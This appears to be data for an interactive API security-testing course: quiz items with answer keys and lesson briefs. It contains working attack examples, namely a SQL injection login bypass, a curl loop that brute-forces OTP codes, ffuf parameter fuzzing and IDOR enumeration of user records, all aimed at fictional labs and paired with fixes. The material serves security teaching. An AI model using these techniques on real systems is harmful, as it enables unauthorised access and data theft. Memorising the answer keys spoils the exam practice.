        "The verbose error is a finding, but the injection behind it is the big one.",
        "Unrelated. You have a live lead on the server.",
      ],
      e: "A quote that breaks the query means injectable. Try the bypass next.",
    },
    {
      id: "a-sqli.2", d: "api",
      q: "Why does `' OR 1=1--` in the username bypass `… WHERE username = '{u}' AND password = '{p}'`?",
      o: [
        "It guesses the admin's password",
        "It closes the string, adds a true condition, comments out the rest",
        "It makes the database return an error that the app treats as a successful login",
        "It encrypts the password so the comparison matches",
      ],
      a: 1,
      x: [
        "No guessing happens.",
        "Correct. `'` ends the username literal, `OR 1=1` makes the WHERE true, and `--` turns `AND password = …` into a comment.",
        "The query succeeds normally. It just returns rows it shouldn't.",
        "SQL injection has nothing to do with encryption.",
      ],
      e: "Read the final query in your head. That's the fastest way to fix a payload that doesn't work.",
    },
    {
      id: "a-sqli.3", d: "api", k: "two",
      q: "Which TWO changes fix the Juniper login properly?",
      o: [
        "Use parameterized queries with `?` placeholders",
        "Block the word `OR` in usernames",
        "Store password hashes (bcrypt or Argon2) and compare them in code, not in the SQL WHERE clause",
        "Return HTTP 200 for every login attempt",
      ],
      a: [0, 2],
      x: [
        "Correct. This closes the injection.",
        "A blocklist is trivially bypassed (`||`, `oR`, other payloads) and blocks real names.",
        "Correct. This also fixes plaintext passwords, and removes the password from the query entirely.",
        "Hiding the status code doesn't stop the injection.",
      ],
      e: "Close the injection (parameters) and stop storing plaintext passwords (hashes).",
    },
    {
      id: "a-auth.1", d: "api",
      q: "Marlow Fitness's app uses the OAuth 2.0 implicit flow with the redirect `marlow://callback#access_token=…`. What is the MOST significant risk?",
      o: [
        "Another app claiming `marlow://` can grab the token",
        "Implicit flow tokens are encrypted with a weak cipher",
        "The token expires too slowly",
        "The app needs the INTERNET permission",
      ],
      a: 0,
      x: [
        "Correct. Custom schemes aren't owned, and the token itself rides in the URL. Use Auth Code + PKCE with a claimed https redirect.",
        "Made up. Tokens aren't encrypted by the flow.",
        "Possible, but secondary to handing the token to the wrong app.",
        "Every network app needs INTERNET. That's not a risk.",
      ],
      e: "Implicit flow puts the token in a URL. URLs leak.",
    },
    {
      id: "a-auth.2", d: "api",
      q: "In PKCE, what stops an attacker who intercepted the authorization `code` from getting tokens?",
      o: [
        "The code is encrypted with the user's password",
        "The code is valid for only one second",
        "The attacker's device has a different IP address",
        "The token request needs the `code_verifier` too",
      ],
      a: 3,
      x: [
        "Codes aren't encrypted with passwords.",
        "Codes are short-lived, but a fast attacker could still win that race.",
        "IP addresses aren't part of PKCE.",
        "Correct. The server checks SHA-256(verifier) against the challenge sent at the start.",
      ],
      e: "PKCE proves the app that started the login is the one finishing it.",
    },
    {
      id: "a-auth.3", d: "api", k: "two",
      q: "Which TWO findings belong under broken authentication (API2:2023)?",
      o: [
        "A session token still works after the user logs out",
        "`GET /api/orders/5` returns another user's order",
        "A password-reset code is 4 digits and never expires",
        "The API returns the full user object, including fields the app never shows",
      ],
      a: [0, 2],
      x: [
        "Correct. The session isn't revoked.",
        "That's BOLA (API1), an authorization problem.",
        "Correct. A guessable, permanent reset code breaks authentication.",
        "That's excessive data exposure (API3, Broken Object Property Level Authorization).",
      ],
      e: "Authentication answers \"who are you?\". Authorization answers \"may you?\". Keep the categories apart.",
    },
    {
      id: "a-cookie.1", d: "api",
      q: "A Python script reads `jar.txt` and skips every line starting with `#`. It finds no session cookie, but `curl -b jar.txt` works. Why?",
      o: [
        "The cookie expired between the two runs",
        "curl encrypts the jar file",
        "HttpOnly cookies are written on `#HttpOnly_` lines",
        "Python can't read tab-separated files",
      ],
      a: 2,
      x: [
        "Then `curl -b` would fail too.",
        "The jar is plain text.",
        "Correct. The prefix marks HttpOnly. Read the `Set-Cookie` header, or handle the prefix.",
        "Python reads tabs fine.",
      ],
      e: "Read `Set-Cookie` directly (`curl -i`) when you need the raw cookie value.",
    },
    {
      id: "a-cookie.2", d: "api", k: "text",
      q: "A Flask app sets `Set-Cookie: session=eyJyb2xlIjoic3RhZmYiLCJ1aWQiOjEyfQ.Z1x9Qw.k3Vb…; HttpOnly`. Decode the first part and type the `uid` value.",
      ans: ["12"],
      e: "`echo 'eyJyb2xlIjoic3RhZmYiLCJ1aWQiOjEyfQ' | base64 -d` gives `{\"role\":\"staff\",\"uid\":12}`. (Add `==` if base64 complains about padding.) Signed, not encrypted.",
    },
    {
      id: "a-cookie.3", d: "api",
      q: "Juniper's Flask app uses `app.secret_key = \"juniper-dev-secret\"`, and the value ships in a public repo. What can an attacker do?",
      o: [
        "Read the session cookie, which they couldn't do before",
        "Nothing. The secret only matters for HTTPS",
        "Make the server's cookies HttpOnly",
        "Forge a signed cookie and become any user",
      ],
      a: 3,
      x: [
        "The payload was always readable. The key protects against changes, not reading.",
        "The secret key signs sessions. It has nothing to do with TLS.",
        "HttpOnly is a cookie flag, not something the key controls.",
        "Correct. With the signing key, forged cookies pass verification: full session forgery.",
      ],
      e: "A weak or leaked signing key turns \"tamper-evident\" into \"tamper-friendly\".",
    },
  ],
});

// ─────────────── Rate Limit Row · Fuzz Flyover (optional) · API Junction ───────────────
METRO_FILL({
  stations: {
    "a-rate": {
      brief: `
<p>When an API lets you try <b>without limits</b>, short secrets fall: 4- or 6-digit OTPs, reset codes, PINs, coupon codes. OWASP files this under <b>API4:2023 Unrestricted Resource Consumption</b>, and abuse of a business flow (like mass sign-ups) under <b>API6:2023</b>.</p>
<pre>$ for c in $(seq -w 0 9999); do
>   r=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$API/otp/verify" -d "code=$c")
>   [ "$r" != 401 ] &amp;&amp; { echo "code $c → $r"; break; }
> done</pre>
<p>(That endpoint is an illustration. The Juniper lab doesn't have it.) What a defended API does instead:</p>
<table class="t">
<tr><th>Control</th><th>Example</th></tr>
<tr><td>Attempt limits</td><td>5 tries per code, then the code is burned</td></tr>
<tr><td>Throttling</td><td><code>429 Too Many Requests</code> with <code>Retry-After</code></td></tr>
<tr><td>Expiry</td><td>OTPs valid for 5 minutes, used once</td></tr>
<tr><td>Lockout or step-up</td><td>CAPTCHA or account lock after repeated failures</td></tr>
</table>
<div class="callout key"><b>Key idea:</b> prove rate-limit findings <b>gently</b>: show that 50–100 requests are all processed with no 429 and no lockout. You don't need to crack the code to prove the risk.</div>
<div class="callout tip"><b>Exam tip:</b> <b>password brute-forcing is a last resort</b> in a timed exam. If you're about to brute-force a login, try SQL injection or a key from the binaries first.</div>
<div class="callout ride"><b>Ride it (InsecureBankv2, 15 minutes):</b> send its login request 30 times with wrong passwords (a curl loop or Burp Repeater). Is there any lockout, delay or 429? Write a two-line finding.</div>
<p class="src">Read more: <a href="https://owasp.org/API-Security/editions/2023/en/0xa4-unrestricted-resource-consumption/" target="_blank" rel="noopener">API4:2023</a> · <a href="https://owasp.org/API-Security/editions/2023/en/0xa6-unrestricted-access-to-sensitive-business-flows/" target="_blank" rel="noopener">API6:2023</a></p>`,
      tasks: [
        {
          type: "spot",
          prompt: "A fictional OTP check. <b>Tap the 2 lines that make it brute-forceable.</b>",
          file: "otp.py",
          lines: [
            "@app.post(\"/otp/verify\")",
            "def verify():",
            "    user = current_user()",
            "    code = request.form.get(\"code\", \"\")",
            "    if code == otp_store[user.id][\"code\"]:",
            "        otp_store.pop(user.id)",
            "        return jsonify(ok=True)",
            "    return jsonify(error=\"wrong code\"), 401",
          ],
          bugs: {
            4: "<b>No expiry check.</b> The stored code stays valid forever, so an attacker has unlimited time.",
            7: "<b>A wrong guess costs nothing.</b> No counter, no lockout, no 429: just try the next code. Count failures per user and burn the code after about 5 (API4:2023).",
          },
          notes: {
            2: "Tying the OTP to the logged-in user is correct.",
            5: "Deleting the code after success makes it single-use, which is good.",
          },
          e: "Attempt limits plus expiry turn a 4- or 6-digit code from crackable into safe.",
        },
        { type: "mcq", id: "a-rate.1" },
        { type: "mcq", id: "a-rate.2" },
        { type: "mcq", id: "a-rate.3" },
        { type: "mcq", id: "a7" },
      ],
    },

    "a-ffuf": {
      brief: `
<p>APIs often accept <b>parameters the app never sends</b>: debug switches, filters, export options. You find them by fuzzing names from a wordlist and watching for responses that <b>differ from the baseline</b>.</p>
<h3>1. Measure the baseline</h3>
<pre>$ curl -s -b jar.txt "$API/portal/report?zzz=1" -w '  [%{http_code} size=%{size_download}]\\n'
{"items":12,"report":"weekly summary"}
  [200 size=39]</pre>
<h3>2. Fuzz names, and filter out the baseline size</h3>
<pre>$ ffuf -u "$API/portal/report?FUZZ=1" -w params.txt -b "session=eyJ1aWQiOjJ9.axMxSQ.1oXcxcVd_hnaabmwZu5WE8nCEqI" -mc all -fs 39
period                  [Status: 400, Size: 42, Words: 5, Lines: 2, Duration: 3ms]
branch                  [Status: 400, Size: 32, Words: 3, Lines: 2, Duration: 3ms]</pre>
<table class="t">
<tr><th>Flag</th><th>Meaning</th></tr>
<tr><td><code>FUZZ</code></td><td>The place each wordlist entry goes</td></tr>
<tr><td><code>-b</code></td><td>Cookie (raw value, see Cookie Jar Corner)</td></tr>
<tr><td><code>-mc all</code></td><td>Show every status code, including 400 (by default ffuf hides some)</td></tr>
<tr><td><code>-fs 39</code></td><td>Hide responses of size 39 (the baseline)</td></tr>
<tr><td><code>-ac</code></td><td>Auto-calibrate the filter (try <code>-fs</code> if it hides everything)</td></tr>
</table>
<h3>3. Confirm with distinct errors, then use them</h3>
<pre>$ curl -s -b jar.txt "$API/portal/report?period=1"
{"error":"period must look like 2026-Q1"}
$ curl -s -b jar.txt "$API/portal/report?branch=1"
{"error":"unknown branch code"}
$ curl -s -b jar.txt "$API/portal/report?period=2026-Q1&amp;branch=NW"
{"branch":"North Wharf","controlled_items":4,"duty_pharmacist":"Nora Adler","period":"2026-Q1"}</pre>
<p>Two <b>different</b> error messages confirm two real parameters, and each message tells you what it wants. POST bodies are fuzzed the same way: <code>-X POST -d 'FUZZ=1'</code> for forms, or <code>-d '{"FUZZ":"1"}' -H 'Content-Type: application/json'</code>.</p>
<h3>Debug switches</h3>
<pre>$ curl -s -H 'x-api-key: jp_android_5f2c81d9a4e7' "$API/api/v1/log?user_id=9&amp;loglevel=trace"
{"context":{"dob":"1968-07-21","full_name":"Sara Novak","phone":"+00 555 0109"},"events":3,"last_seen":"2026-02-21T08:14:03Z","level":"trace","user_id":9}</pre>
<div class="callout key"><b>Key idea:</b> words like <code>debug</code>, <code>trace</code>, <code>verbose</code>, <code>loglevel</code> and <code>test</code> are worth trying on every endpoint. Debug output often leaks personal data (API3 and API8).</div>
<div class="callout ride"><b>Ride it (Lab Depot, 20 minutes):</b> log in to Juniper's portal, read the raw cookie from <code>Set-Cookie</code>, measure the baseline, and run ffuf with <code>lab/params.txt</code>. Find both hidden parameters, then the valid branch codes, by reading the errors.</div>
<p class="src">Read more: <a href="https://github.com/ffuf/ffuf" target="_blank" rel="noopener">ffuf</a> · <a href="https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/" target="_blank" rel="noopener">API8:2023 Security Misconfiguration</a></p>`,
      tasks: [
        {
          type: "term",
          prompt: "Fuzz GET parameter names on <code>$API/portal/report</code> with <code>params.txt</code>, sending the cookie <code>session=abc123</code>, showing all status codes and <b>hiding the 39-byte baseline</b>.",
          accept: [/^ffuf (?=.*-u ["']?\$API\/portal\/report\?FUZZ=1["']?)(?=.*-w params\.txt)(?=.*-b ["']?session=abc123["']?)(?=.*-mc all)(?=.*-fs 39)(-u ["']?\$API\/portal\/report\?FUZZ=1["']? |-w params\.txt |-b ["']?session=abc123["']? |-mc all |-fs 39 ?)+$/i],
          hint: "<code>ffuf -u \"$API/portal/report?FUZZ=1\" -w params.txt -b \"session=abc123\" -mc all -fs 39</code>",
          solution: "ffuf -u \"$API/portal/report?FUZZ=1\" -w params.txt -b \"session=abc123\" -mc all -fs 39",
          out: "period                  [Status: 400, Size: 42, Words: 5, Lines: 2, Duration: 3ms]\nbranch                  [Status: 400, Size: 32, Words: 3, Lines: 2, Duration: 3ms]",
          e: "Everything with the baseline size is hidden, so only the two names that change the answer remain. Confirm each one by hand with curl.",
        },
        { type: "mcq", id: "a-ffuf.1" },
        { type: "mcq", id: "a-ffuf.2" },
        { type: "mcq", id: "a-ffuf.3" },
      ],
    },

    "a-top10": {
      brief: `
<p>The <b>OWASP API Security Top 10 (2023)</b> is to APIs what the Mobile Top 10 is to apps. Use it to <b>name</b> server-side findings:</p>
<table class="t">
<tr><td><b>API1</b></td><td>Broken Object Level Authorization (BOLA / IDOR)</td></tr>
<tr><td><b>API2</b></td><td>Broken Authentication</td></tr>
<tr><td><b>API3</b></td><td>Broken Object Property Level Authorization (excessive data exposure, mass assignment)</td></tr>
<tr><td><b>API4</b></td><td>Unrestricted Resource Consumption</td></tr>
<tr><td><b>API5</b></td><td>Broken Function Level Authorization (admin functions for normal users)</td></tr>
<tr><td><b>API6</b></td><td>Unrestricted Access to Sensitive Business Flows</td></tr>
<tr><td><b>API7</b></td><td>Server Side Request Forgery</td></tr>
<tr><td><b>API8</b></td><td>Security Misconfiguration (debug modes, verbose errors)</td></tr>
<tr><td><b>API9</b></td><td>Improper Inventory Management (old or staging APIs left running)</td></tr>
<tr><td><b>API10</b></td><td>Unsafe Consumption of APIs</td></tr>
</table>
<h3>The whole line as one chain</h3>
<pre>APK/IPA strings → base URL + x-api-key          (Base URL Bay)
SQLi on /api/login → JWT                        (Login Loop)
JWT + /api/user/{1..10} → everyone's dob         (BOLA Blvd)
ffuf on /portal/report → period, branch          (Fuzz Flyover)
loglevel=trace → phone numbers                   (Fuzz Flyover)</pre>
<div class="callout key"><b>Key idea:</b> exam API questions are usually <b>chains</b>. When you're stuck, ask what the last step gave you (a key? a token? an ID?), and where else that thing could be used.</div>
<div class="callout tip"><b>Next stop:</b> this is an interchange with <b>Malware Analysis</b>. Same tools, but now the app itself is the attacker.</div>
<div class="callout ride"><b>Ride it (Lab Depot, full chain, 30 minutes):</b> from nothing but <code>params.txt</code> and the API address, get the duty pharmacist's name for branch NW in 2026-Q1, and Sara Novak's phone number. Note every finding with its API Top 10 number.</div>
<p class="src">Read more: <a href="https://owasp.org/API-Security/editions/2023/en/0x11-t10/" target="_blank" rel="noopener">OWASP API Security Top 10 (2023)</a></p>`,
      tasks: [
        {
          type: "match",
          prompt: "Match each Juniper finding to its OWASP API Top 10 (2023) item.",
          pairs: [
            ["Any token reads /api/user/{any id}", "API1 BOLA"],
            ["SQL injection login hands out a JWT", "API2 Broken Authentication"],
            ["loglevel=trace adds phone and DOB", "API3 Broken Object Property Level Authorization"],
            ["Unlimited OTP guesses", "API4 Unrestricted Resource Consumption"],
            ["A normal user calls /admin/deleteUser", "API5 Broken Function Level Authorization"],
          ],
          e: "Some findings fit more than one item (the trace leak is also API8 misconfiguration). Pick the one that names the root cause, and mention the other.",
        },
        { type: "mcq", id: "a-top10.1" },
        { type: "mcq", id: "a-top10.2" },
        { type: "mcq", id: "a-top10.3" },
        { type: "mcq", id: "a8" },
      ],
    },
  },

  questions: [
    {
      id: "a-rate.1", d: "api",
      q: "A password-reset API accepts a 6-digit code with unlimited attempts and no expiry. How do you BEST demonstrate the risk safely?",
      o: [
        "Send 1,000,000 requests until you hit the right code on a real customer account",
        "Send ~100 wrong codes to your own account, and show none are blocked",
        "Assume it's fine, because 6 digits is a lot of combinations",
        "Report it only if the server crashes",
      ],
      a: 1,
      x: [
        "That's noisy, can harm a real user, and isn't needed to prove the point.",
        "Correct. Show the missing control with a bounded test against your own account.",
        "1,000,000 options with no limit is minutes of scripted traffic.",
        "DoS is out of scope, and a crash is a different finding.",
      ],
      e: "Prove the absence of limits. Don't run the full attack.",
    },
    {
      id: "a-rate.2", d: "api",
      q: "Which server response shows that a rate limit is in place?",
      o: [
        "`200 OK` with a slightly slower response time",
        "`404 Not Found`",
        "`500 Internal Server Error`",
        "`429 Too Many Requests`",
      ],
      a: 3,
      x: [
        "Slower answers that still succeed are not a limit.",
        "That means the resource doesn't exist.",
        "That's a server error, not a control.",
        "Correct. 429 is the standard throttling response.",
      ],
      e: "429 plus Retry-After is the textbook signal (RFC 6585).",
    },
    {
      id: "a-rate.3", d: "api",
      q: "In the exam, a login form resists `' OR 1=1--`. You have 8 hours left. What is the BEST next move?",
      o: [
        "Start a long password brute force with the provided wordlist",
        "Try SQLi variants, and hunt the binaries for keys",
        "Give up on this app",
        "Ask the proctor for a password",
      ],
      a: 1,
      x: [
        "The wordlist is for parameter names. Brute force is slow and a last resort.",
        "Correct. Variants (`admin'--`, the password field) and secrets in the binaries are the expected paths.",
        "There's plenty of time, so pin it and come back after other work.",
        "Proctors don't give answers.",
      ],
      e: "Injection variants and secrets in the binaries beat brute force.",
    },
    {
      id: "a-ffuf.1", d: "api",
      q: "Your ffuf run with `-ac` shows no results, but you know hidden parameters exist. What should you change?",
      o: [
        "Measure the baseline, then use `-fs <size>`",
        "Remove `-mc all`, because it hides 400 responses",
        "Use a bigger wordlist from the internet",
        "Switch from GET to DELETE",
      ],
      a: 0,
      x: [
        "Correct. Auto-calibration can filter too much. An explicit size filter shows exactly what differs.",
        "Backwards. `-mc all` is what lets 400s show up.",
        "There's no internet in the lab, and the word may already be in your list.",
        "Changing the method changes the test, not the filter problem.",
      ],
      e: "Baseline first, then `-fs`. Distinct error messages confirm each hit.",
    },
    {
      id: "a-ffuf.2", d: "api", k: "two",
      q: "ffuf on `/portal/report?FUZZ=1` (baseline 200, size 39) lists these results. Which TWO are real hidden parameters?",
      out: "debug     [Status: 200, Size: 39, Words: 2, Lines: 2]\nperiod    [Status: 400, Size: 42, Words: 5, Lines: 2]\nbranch    [Status: 400, Size: 32, Words: 3, Lines: 2]\nverbose   [Status: 200, Size: 39, Words: 2, Lines: 2]",
      o: [
        "`debug`",
        "`period`",
        "`branch`",
        "`verbose`",
      ],
      a: [1, 2],
      x: [
        "Same status and size as the baseline: ignored by the server (you forgot `-fs 39`).",
        "Correct. A different status and size, with its own error.",
        "Correct. A different size from period, so a different error, so a second real parameter.",
        "Same as the baseline: ignored.",
      ],
      e: "Real parameters change the response. Same size as the baseline means noise.",
    },
    {
      id: "a-ffuf.3", d: "api", k: "text", ci: true,
      q: "A practice API returns these errors. Type the `loglevel` value that is MOST likely to leak personal data.",
      out: "$ curl -s \"$API/v1/audit?id=3&loglevel=x\"\n{\"error\":\"loglevel must be one of: info, warn, debug, trace\"}",
      ans: ["trace"],
      e: "The error lists the allowed values. `trace` is the most verbose level by convention, and verbose levels are where personal data tends to leak. Always try the most verbose level.",
    },
    {
      id: "a-top10.1", d: "api",
      q: "Adding `\"role\":\"admin\"` to a profile-update request makes you an admin. Which API Top 10 (2023) item fits BEST?",
      o: [
        "API1 Broken Object Level Authorization (BOLA / IDOR)",
        "API3 Broken Object Property Level Authorization",
        "API7 Server Side Request Forgery",
        "API9 Improper Inventory Management",
      ],
      a: 1,
      x: [
        "You're editing your own object, so the object is yours. The problem is which property you may set.",
        "Correct. The server accepts a property the client should never control.",
        "No server-side request to another host is involved.",
        "This is about forgotten API versions, not this request.",
      ],
      e: "Wrong object means API1. Wrong property on your object means API3.",
    },
    {
      id: "a-top10.2", d: "api",
      q: "The app uses `/api/v2/`, but `/api/v1/` still answers, without the authorization checks added in v2. Which item fits BEST?",
      o: [
        "API10 Unsafe Consumption of APIs",
        "API4 Unrestricted Resource Consumption",
        "API8 Security Misconfiguration",
        "API9 Improper Inventory Management",
      ],
      a: 3,
      x: [
        "That's about the server trusting third-party APIs.",
        "That's about missing limits.",
        "Related, but the root cause is a forgotten old version still deployed.",
        "Correct. Old or undocumented versions left running.",
      ],
      e: "Always try the older version number when you see `/v2/`.",
    },
    {
      id: "a-top10.3", d: "api", k: "text", ci: true,
      q: "Chain question on the practice lab. The portal report for branch NW and period 2026-Q1 names a duty pharmacist. Type that person's date of birth (YYYY-MM-DD).",
      out: "$ curl -s -b jar.txt \"$API/portal/report?period=2026-Q1&branch=NW\"\n{\"branch\":\"North Wharf\",\"controlled_items\":4,\"duty_pharmacist\":\"Nora Adler\",\"period\":\"2026-Q1\"}\n$ for i in 1 2 3; do curl -s -H \"Authorization: Bearer $TOKEN\" \"$API/api/user/$i\"; echo; done\n{\"dob\":\"1979-02-14\",\"full_name\":\"Nora Adler\",\"id\":1}\n{\"dob\":\"1990-06-30\",\"full_name\":\"Bea Okafor\",\"id\":2}\n{\"dob\":\"1987-11-02\",\"full_name\":\"Tomas Ilie\",\"id\":3}",
      ans: ["1979-02-14"],
      e: "The report names Nora Adler, and the IDOR loop maps her to id 1 with dob 1979-02-14. Two APIs, joined by name.",
    },
  ],
});
